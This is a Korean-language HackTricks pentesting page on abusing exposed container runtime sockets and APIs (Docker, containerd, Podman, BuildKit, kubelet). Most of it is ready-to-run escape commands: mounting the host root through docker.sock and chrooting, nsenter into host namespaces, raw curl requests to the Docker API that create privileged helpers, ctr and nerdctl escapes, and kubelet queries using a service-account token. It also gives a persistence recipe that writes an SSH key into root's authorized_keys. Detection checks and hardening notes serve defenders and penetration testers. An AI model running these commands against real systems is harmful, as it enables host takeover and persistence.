# <span class="translation-source-anchor" id="runtime-api-and-daemon-exposure"></span>런타임 API 및 데몬 노출

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>개요

실제 컨테이너 침해 사례 중 상당수는 네임스페이스 탈출로 시작하지 않습니다. 런타임 제어 평면에 접근하는 것에서 시작됩니다. 워크로드가 마운트된 Unix 소켓이나 외부에 노출된 TCP 리스너를 통해 `dockerd`, `containerd`, CRI-O, Podman 또는 kubelet과 통신할 수 있다면, 공격자는 더 높은 권한을 가진 새 컨테이너를 요청하거나, 호스트 파일 시스템을 마운트하거나, 호스트 네임스페이스에 참여하거나, 민감한 노드 정보를 가져올 수 있습니다. 이런 경우 런타임 API가 실제 보안 경계이며, 이를 침해하는 것은 사실상 호스트를 침해하는 것과 다름없습니다.

따라서 런타임 소켓 노출은 커널 보호와 별도로 문서화해야 합니다. 일반적인 seccomp, 기능(capability), MAC 격리를 적용한 컨테이너라도 `/var/run/docker.sock` 또는 `/run/containerd/containerd.sock`을 컨테이너 내부에 마운트하면 API 호출 한 번으로 호스트가 침해될 수 있습니다. 현재 컨테이너의 커널 격리가 설계대로 정확히 작동하고 있더라도 런타임 관리 평면은 완전히 노출되어 있을 수 있습니다.

## <span class="translation-source-anchor" id="daemon-access-models"></span>데몬 액세스 모델

Docker Engine은 전통적으로 로컬 Unix 소켓 `unix:///var/run/docker.sock`을 통해 권한이 높은 API를 노출합니다. 과거에는 `tcp://0.0.0.0:2375`와 같은 TCP 리스너나 TLS로 보호되는 `2376` 리스너를 통해 원격으로도 노출되었습니다. 강력한 TLS와 클라이언트 인증 없이 데몬을 원격에 노출하면 Docker API가 사실상 원격 루트 인터페이스가 됩니다.

containerd, CRI-O, Podman, kubelet도 이와 유사한 중대한 영향을 미칠 수 있는 공격 표면을 노출합니다. 이름과 작업 흐름은 다르지만 원리는 같습니다. 인터페이스를 통해 호출자가 워크로드를 생성하거나, 호스트 경로를 마운트하거나, 자격 증명을 가져오거나, 실행 중인 컨테이너를 변경할 수 있다면, 이는 권한이 높은 관리 채널이므로 그에 맞게 다뤄야 합니다.

컨테이너 관리 웹 UI도 로컬 계정에 소켓 직접 접근 권한을 주지 않고 동일한 경계를 노출할 수 있습니다. 예를 들어 [Portainer 이슈 #493](https://github.com/portainer/portainer/issues/493)에는 오래된 1.11.1 빌드에서 인증 없이 관리자 암호를 재설정할 수 있었던 문제가 기록되어 있습니다. 로컬에서 접근할 수 있는 UI는 추가 검토의 단서로만 취급하세요. 설치된 빌드와 인증 동작, 실제 관리자 제어 권한, 그리고 해당 UI가 관리하는 엔드포인트에서 쓰기 가능한 호스트 바인드 마운트를 사용해 컨테이너를 생성할 수 있는지 확인하세요. [Portainer 문서](https://docs.portainer.io/admin/environments/add/docker/socket)에 따르면 소켓을 사용하는 관리 기능에는 Docker 소켓 액세스가 필요합니다. 루트리스 엔드포인트나 제한된 엔드포인트를 사용하면 호스트에 미치는 영향이 달라집니다. 프로세스 이름, 포트 또는 버전 문자열만으로 인증 취약점이나 호스트 루트 권한을 추론하지 마세요.

확인해 볼 만한 일반적인 로컬 경로는 다음과 같습니다.

```text
/var/run/docker.sock
/run/docker.sock
/run/containerd/containerd.sock
/var/run/crio/crio.sock
/run/podman/podman.sock
/var/run/kubelet.sock
/run/buildkit/buildkitd.sock
/run/firecracker-containerd.sock
```

오래된 스택이나 특수한 스택에서는 `dockershim.sock`, `frakti.sock` 또는 `rktlet.sock`과 같은 엔드포인트도 노출될 수 있습니다. 현대적인 환경에서는 흔하지 않지만, 이런 엔드포인트는 일반 애플리케이션 소켓이 아니라 런타임 제어 표면을 나타내므로 발견되면 동일한 주의를 기울여야 합니다.

### <span class="translation-source-anchor" id="validate-equivalent-docker-api-mount-forms-at-the-management-proxy"></span>관리 프록시에서 이에 해당하는 Docker API 마운트 형식을 검증하세요

관리 UI에서 컨테이너 생성은 허용하면서 호스트 바인드 마운트는 금지할 수 있습니다. `HostConfig.Binds` 문자열과 `HostConfig.Mounts` 객체 모두 Docker API를 통해 바인드 마운트를 요청할 수 있습니다. Portainer의 컨테이너 생성 프록시는 `Binds`는 검사했지만 `Mounts` 항목 중 `Type: "bind"`인 항목은 놓쳤습니다. 컨테이너 생성 권한이 있는 인증된 비관리자는 바인드 마운트 제한에도 불구하고 대체 필드를 사용할 수 있었습니다.<sup>[[3]](#references)[[4]](#references)</sup> 관련 요청 본문의 일부는 다음과 같습니다:<sup>[[3]](#references)</sup>

```json
{
  "HostConfig": {
    "Mounts": [{"Type": "bind", "Source": "/host/path", "Target": "/mnt/host"}]
  }
}
```

영향을 받는 프록시가 요청을 수락하면 데몬은 자체 권한으로 소스를 마운트합니다. 읽기-쓰기 마운트를 사용하면 컨테이너에서 호스트 파일에 접근할 수 있습니다. 이는 프록시의 권한 부여 공백이지, Docker 데몬에 대한 비인증 접근은 아닙니다. 프록시의 바인드 마운트 제한을 평가할 때는 두 가지 API 형식을 모두 테스트하세요.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="secure-remote-access"></span>안전한 원격 액세스

데몬을 로컬 소켓 너머로 노출해야 한다면 TLS로 연결을 보호하고, 데몬이 클라이언트를, 클라이언트가 데몬을 검증할 수 있도록 상호 인증을 적용하는 것이 좋습니다. 편의를 위해 Docker 데몬을 일반 HTTP로 열어 두던 오래된 관행은 컨테이너 관리에서 가장 위험한 실수 중 하나입니다. API를 통해 권한이 높은 컨테이너를 직접 생성할 수 있기 때문입니다.

과거 Docker 구성 패턴은 다음과 같았습니다:

```bash
DOCKER_OPTS="-H unix:///var/run/docker.sock -H tcp://192.168.56.101:2376"
sudo service docker restart
```

systemd 기반 호스트에서는 데몬 통신이 `fd://`로 표시될 수도 있습니다. 이는 프로세스가 소켓에 직접 바인딩하는 대신 systemd가 미리 연 소켓을 상속한다는 뜻입니다. 중요한 교훈은 정확한 구문이 아니라 보안상의 결과입니다. 데몬이 엄격한 권한으로 보호되는 로컬 소켓 이외의 경로에서 수신 대기하는 순간, 전송 보안과 클라이언트 인증은 선택적 보안 강화가 아니라 필수 요건이 됩니다.

## <span class="translation-source-anchor" id="abuse"></span>악용

런타임 소켓이 있다면 어떤 소켓인지, 호환되는 클라이언트가 있는지, 원시 HTTP 또는 gRPC 접근이 가능한지 확인하세요:

```bash
find / -maxdepth 3 \( -name docker.sock -o -name containerd.sock -o -name crio.sock -o -name podman.sock -o -name kubelet.sock \) 2>/dev/null
ss -xl | grep -E 'docker|containerd|crio|podman|kubelet' 2>/dev/null
docker -H unix:///var/run/docker.sock version 2>/dev/null
podman --url unix:///run/podman/podman.sock info 2>/dev/null
nerdctl --address /run/containerd/containerd.sock --namespace k8s.io ps 2>/dev/null
ctr --address /run/containerd/containerd.sock images ls 2>/dev/null
crictl --runtime-endpoint unix:///run/containerd/containerd.sock ps 2>/dev/null
crictl --runtime-endpoint unix:///var/run/crio/crio.sock ps 2>/dev/null
buildctl --addr unix:///run/buildkit/buildkitd.sock debug workers 2>/dev/null
```

이 명령들은 경로가 유효하지 않은 경우, 소켓이 마운트되어 있지만 접근할 수 없는 경우, 권한이 높은 API가 활성화된 경우를 구분하는 데 유용합니다. 클라이언트가 성공하면, 다음으로 API를 통해 호스트 바인드 마운트나 호스트 네임스페이스 공유를 사용하는 새 컨테이너를 실행할 수 있는지 확인해야 합니다.

### <span class="translation-source-anchor" id="when-no-client-is-installed"></span>클라이언트가 설치되어 있지 않은 경우

`docker`, `podman` 또는 기타 사용하기 편리한 CLI가 없다고 해서 소켓이 안전한 것은 아닙니다. Docker Engine은 Unix 소켓을 통해 HTTP를 사용하며, Podman은 `podman system service`를 통해 Docker 호환 API와 Libpod 네이티브 API를 모두 제공합니다. 따라서 `curl`만 있는 최소 환경에서도 데몬을 제어할 수 있습니다:

```bash
curl --unix-socket /var/run/docker.sock http://localhost/_ping
curl --unix-socket /var/run/docker.sock http://localhost/v1.54/images/json
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"Image":"ubuntu:24.04","Cmd":["id"],"HostConfig":{"Binds":["/:/host"]}}' \
  -X POST http://localhost/v1.54/containers/create

curl --unix-socket /run/podman/podman.sock http://d/_ping
curl --unix-socket /run/podman/podman.sock http://d/v1.40.0/images/json
```

`open_basedir`로 제한된 PHP 코드 실행의 경우, PHP 프로세스에 연결할 OS 권한이 있다면 [Unix 소켓 연결은 별도의 경로로 남아 있습니다](../../../network-services-pentesting/pentesting-web/php-tricks-esp/php-useful-functions-disable_functions-open_basedir-bypass/#unix-sockets-outside-open_basedir).

이는 침해 후 단계에서 중요합니다. 방어자가 흔히 사용하는 클라이언트 바이너리는 제거하면서 관리 소켓은 마운트된 채로 두는 경우가 있기 때문입니다. Podman 호스트에서는 rootful 배포와 rootless 배포 간에 중요한 경로가 다르다는 점을 기억하세요. rootful 서비스 인스턴스는 `unix:///run/podman/podman.sock`, rootless 인스턴스는 `unix://$XDG_RUNTIME_DIR/podman/podman.sock`를 사용합니다.

### <span class="translation-source-anchor" id="full-example-docker-socket-to-host-root"></span>전체 예시: Docker 소켓을 통한 호스트 루트 권한 획득

`docker.sock`에 접근할 수 있다면, 전형적인 탈출 방법은 호스트 루트 파일 시스템을 마운트하는 새 컨테이너를 시작한 다음 그 안에서 `chroot`하는 것입니다:

```bash
docker -H unix:///var/run/docker.sock images
docker -H unix:///var/run/docker.sock run --rm -it -v /:/host ubuntu:24.04 chroot /host /bin/bash
```

이 방법을 사용하면 Docker 데몬을 통해 호스트에서 직접 루트 권한으로 명령을 실행할 수 있습니다. 영향은 파일 읽기에만 국한되지 않습니다. 새 컨테이너에 들어간 공격자는 호스트 파일을 변경하고, 인증 정보를 수집하고, 지속성을 심거나, 추가 권한이 있는 워크로드를 시작할 수 있습니다.

### <span class="translation-source-anchor" id="full-example-docker-socket-to-host-namespaces"></span>전체 예시: Docker 소켓을 통한 호스트 네임스페이스 접근

공격자가 파일 시스템에만 접근하는 대신 네임스페이스 진입을 선호하는 경우:

```bash
docker -H unix:///var/run/docker.sock run --rm -it --pid=host --privileged ubuntu:24.04 bash
nsenter --target 1 --mount --uts --ipc --net --pid -- bash
```

이 방법은 현재 컨테이너를 악용하는 대신, 런타임에 호스트 네임스페이스를 명시적으로 노출하는 새 컨테이너를 만들도록 요청해 호스트에 접근합니다.

### <span class="translation-source-anchor" id="docker-socket-persistence-pattern"></span>Docker 소켓을 이용한 지속성 패턴

런타임 제어는 일회성 셸 대신 지속성을 확보하는 데도 사용할 수 있습니다. 일반적인 패턴은 호스트 마운트를 사용하는 보조 컨테이너를 만들고, 마운트된 호스트 파일 시스템에 승인된 접근 자료나 시작 훅을 기록한 뒤 호스트에서 이를 사용하는지 확인하는 것입니다.

예시 형태:

```bash
docker -H unix:///var/run/docker.sock run -d --name helper -v /:/host ubuntu:24.04 sleep infinity
docker -H unix:///var/run/docker.sock exec helper sh -c 'mkdir -p /host/root/.ssh && chmod 700 /host/root/.ssh'
docker -H unix:///var/run/docker.sock cp ./id_ed25519.pub helper:/tmp/key.pub
docker -H unix:///var/run/docker.sock exec helper sh -c 'cat /tmp/key.pub >>/host/root/.ssh/authorized_keys'
```

입증하려는 내용에 따라 systemd 유닛, cron 조각, 애플리케이션 시작 파일 또는 SSH 키를 대상으로 같은 방법을 사용할 수 있습니다. 핵심은 지속적인 변경이 원래 컨테이너에서 추가 권한을 얻어서가 아니라, 런타임 데몬이 가진 호스트 수준의 파일 시스템 권한을 통해 이루어진다는 점입니다.

### <span class="translation-source-anchor" id="raw-docker-api-helper-pivot"></span>원시 Docker API를 이용한 헬퍼 컨테이너 피벗

Docker CLI가 없는 경우에도 Unix 소켓을 통한 HTTP 요청으로 동일한 호스트 마운트 헬퍼 흐름을 수행할 수 있습니다. 일반적인 흐름은 API를 확인하고, 호스트 바인드 마운트를 사용하는 헬퍼 컨테이너를 생성한 다음 시작하고, exec 인스턴스를 생성한 뒤 해당 exec를 시작하는 것입니다.

```bash
curl --unix-socket /var/run/docker.sock http://localhost/_ping
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"Image":"ubuntu:24.04","Cmd":["sleep","3600"],"HostConfig":{"Binds":["/:/host:rw"]}}' \
  -X POST http://localhost/v1.54/containers/create?name=helper
curl --unix-socket /var/run/docker.sock -X POST http://localhost/v1.54/containers/helper/start
curl --unix-socket /var/run/docker.sock \
  -H 'Content-Type: application/json' \
  -d '{"AttachStdout":true,"AttachStderr":true,"Cmd":["chroot","/host","id"]}' \
  -X POST http://localhost/v1.54/containers/helper/exec
```

마지막 `/exec/<id>/start` 요청은 반환된 exec ID에 따라 달라지지만, 정확한 JSON 구성과 상관없이 보안상 핵심은 같습니다. 루트 권한으로 실행되는 Docker 데몬의 원시 API에 접근할 수 있으면 더 강력한 헬퍼 워크로드를 요청할 수 있습니다.

### <span class="translation-source-anchor" id="full-example-containerd-socket"></span>전체 예시: containerd 소켓

마운트된 `containerd` 소켓도 대체로 그만큼 위험합니다:<sup>[[1]](#references)</sup>

```bash
ctr --address /run/containerd/containerd.sock images pull docker.io/library/busybox:latest
ctr --address /run/containerd/containerd.sock run --tty --privileged --mount type=bind,src=/,dst=/host,options=rbind:rw docker.io/library/busybox:latest host /bin/sh
chroot /host /bin/sh
```

Docker와 비슷한 클라이언트가 있다면, `nerdctl`은 `ctr`보다 편리할 수 있습니다. `--privileged`, `--pid=host`, `-v`와 같이 익숙한 플래그를 제공하기 때문입니다:

```bash
nerdctl --address /run/containerd/containerd.sock --namespace k8s.io run --rm -it \
  --privileged --pid=host -v /:/host docker.io/library/alpine:latest sh
chroot /host /bin/sh
```

영향은 마찬가지로 호스트 침해입니다. Docker 전용 도구가 없더라도 다른 런타임 API가 동일한 관리자 권한을 제공할 수 있습니다. Kubernetes 노드에서는 CRI 엔드포인트와 직접 통신하는 `crictl`만으로도 정찰과 컨테이너 상호작용이 가능할 수 있습니다.

### <span class="translation-source-anchor" id="buildkit-socket"></span>BuildKit 소켓

사람들이 흔히 `buildkitd`를 "그저 빌드 백엔드"라고 생각하기 때문에 놓치기 쉽지만, 이 데몬은 여전히 권한이 높은 제어 영역입니다. 공격자는 접근 가능한 `buildkitd.sock`을 통해 임의의 빌드 단계를 실행하고, 워커 기능을 살펴보고, 침해된 환경의 로컬 컨텍스트를 사용할 수 있으며, 데몬이 허용하도록 구성된 경우 `network.host` 또는 `security.insecure`와 같은 위험한 권한 부여를 요청할 수 있습니다.

유용한 초기 상호작용은 다음과 같습니다:

```bash
buildctl --addr unix:///run/buildkit/buildkitd.sock debug workers
buildctl --addr unix:///run/buildkit/buildkitd.sock du
```

데몬이 빌드 요청을 수락한다면, 안전하지 않은 권한 부여를 사용할 수 있는지 테스트합니다:

```bash
buildctl --addr unix:///run/buildkit/buildkitd.sock build \
  --frontend dockerfile.v0 \
  --local context=. \
  --local dockerfile=. \
  --allow network.host \
  --allow security.insecure \
  --output type=local,dest=/tmp/buildkit-out
```

정확한 영향은 데몬 구성에 따라 다르지만, 권한이 높고 권한 부여가 느슨한 BuildKit 서비스는 무해한 개발자 편의 기능이 아닙니다. 특히 CI 러너와 공유 빌드 노드에서는 이를 가치가 높은 또 하나의 관리 표면으로 취급해야 합니다.

### <span class="translation-source-anchor" id="kubelet-api-over-tcp"></span>TCP를 통한 Kubelet API

kubelet은 컨테이너 런타임은 아니지만, 여전히 노드 관리 영역의 일부이며 신뢰 경계를 논의할 때 같은 범위에 포함되는 경우가 많습니다. kubelet 보안 포트 `10250`에 워크로드에서 접근할 수 있거나 노드 자격 증명, kubeconfig 또는 프록시 권한이 노출된 경우, 공격자는 Pod를 열거하고 로그를 가져오거나 노드의 로컬 컨테이너에서 명령을 실행할 수 있습니다. 이때 Kubernetes API 서버의 승인 경로를 거칠 필요가 없습니다.

간단한 탐색부터 시작하세요:

```bash
curl -sk https://127.0.0.1:10250/pods
curl -sk https://127.0.0.1:10250/runningpods/
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null)
curl -sk -H "Authorization: Bearer $TOKEN" https://127.0.0.1:10250/pods
```

kubelet 또는 API 서버 프록시 경로에서 `exec`를 허용한다면, WebSocket을 지원하는 클라이언트로 노드의 다른 컨테이너에서 코드를 실행할 수 있습니다. 또한 `nodes/proxy`에 `get` 권한만 부여해도 생각보다 위험한 이유가 여기에 있습니다. 요청이 명령을 실행하는 kubelet 엔드포인트에 도달할 수 있으며, kubelet과 직접 주고받는 요청은 일반적인 Kubernetes 감사 로그에 기록되지 않습니다.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="checks"></span>점검

이 검사의 목적은 컨테이너가 신뢰 경계 밖에 있어야 했던 관리 영역에 접근할 수 있는지 확인하는 것입니다.

```bash
mount | grep -E '/var/run|/run|docker.sock|containerd.sock|crio.sock|podman.sock|kubelet.sock'
ss -lntp 2>/dev/null | grep -E ':2375|:2376'
env | grep -E 'DOCKER_HOST|CONTAINERD_ADDRESS|CRI_CONFIG_FILE|BUILDKIT_HOST|XDG_RUNTIME_DIR'
find /run /var/run -maxdepth 3 \( -name 'buildkitd.sock' -o -name 'podman.sock' \) 2>/dev/null
```

여기서 주목할 점:

- 마운트된 런타임 소켓은 단순한 정보 노출이 아니라 대개 직접적인 관리 권한을 제공합니다.
- TLS가 적용되지 않은 `2375` 포트의 TCP 리스너는 원격 시스템 장악 상태로 간주해야 합니다.
- `DOCKER_HOST`와 같은 환경 변수는 워크로드가 호스트 런타임과 통신하도록 의도적으로 설계되었음을 드러내는 경우가 많습니다.

## <span class="translation-source-anchor" id="runtime-defaults"></span>런타임 기본값

| 런타임 / 플랫폼 | 기본 상태 | 기본 동작 | 흔히 수동으로 약화하는 방법 |
| --- | --- | --- | --- |
| Docker Engine | 기본적으로 로컬 Unix 소켓 사용 | `dockerd`는 로컬 소켓에서 수신 대기하며, 데몬은 보통 루트 권한으로 실행됩니다. | `/var/run/docker.sock` 마운트, `tcp://...:2375` 노출, `2376`의 취약하거나 누락된 TLS |
| Podman | 기본적으로 데몬리스 CLI 사용 | 일반적인 로컬 사용에는 장기간 실행되는 권한 있는 데몬이 필요하지 않습니다. 다만 `podman system service`를 활성화하면 API 소켓이 노출될 수 있습니다 | `podman.sock` 노출, 서비스를 광범위하게 실행, 루트 권한으로 API 사용 |
| containerd | 로컬 권한 소켓 | 로컬 소켓을 통해 노출되며 일반적으로 상위 수준 도구에서 사용하는 관리 API | `containerd.sock` 마운트, 광범위한 `ctr` 또는 `nerdctl` 액세스, 권한 있는 네임스페이스 노출 |
| CRI-O | 로컬 권한 소켓 | CRI 엔드포인트는 노드 로컬의 신뢰할 수 있는 구성 요소를 위해 설계되었습니다 | `crio.sock` 마운트, 신뢰할 수 없는 워크로드에 CRI 엔드포인트 노출 |
| Kubernetes kubelet | 노드 로컬 관리 API | Kubelet은 Pod에서 광범위하게 접근할 수 없어야 합니다. 인증 및 권한 부여 설정에 따라 액세스 시 Pod 상태, 자격 증명 및 실행 기능이 노출될 수 있습니다 | kubelet 소켓 또는 인증서 마운트, 취약한 kubelet 인증, 호스트 네트워킹과 접근 가능한 kubelet 엔드포인트의 결합 |



## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [containerd 소켓 악용 1부](https://thegreycorner.com/2025/02/12/containerd-socket-exploitation-part-1.html)
- [2] [Kubernetes API 서버 우회 위험](https://kubernetes.io/docs/concepts/security/api-server-bypass-risks/)
- [3] [Portainer 권고 - HostConfig.Mounts를 통한 바인드 마운트 제한 우회](https://github.com/portainer/portainer/security/advisories/GHSA-7fw3-x4r2-g7wc)
- [4] [Securelist - 가상화 보안: ESXi 및 Proxmox 랜섬웨어 사례](https://securelist.com/virtualization-security-esxi-and-proxmox-ransomware-cases/121819)
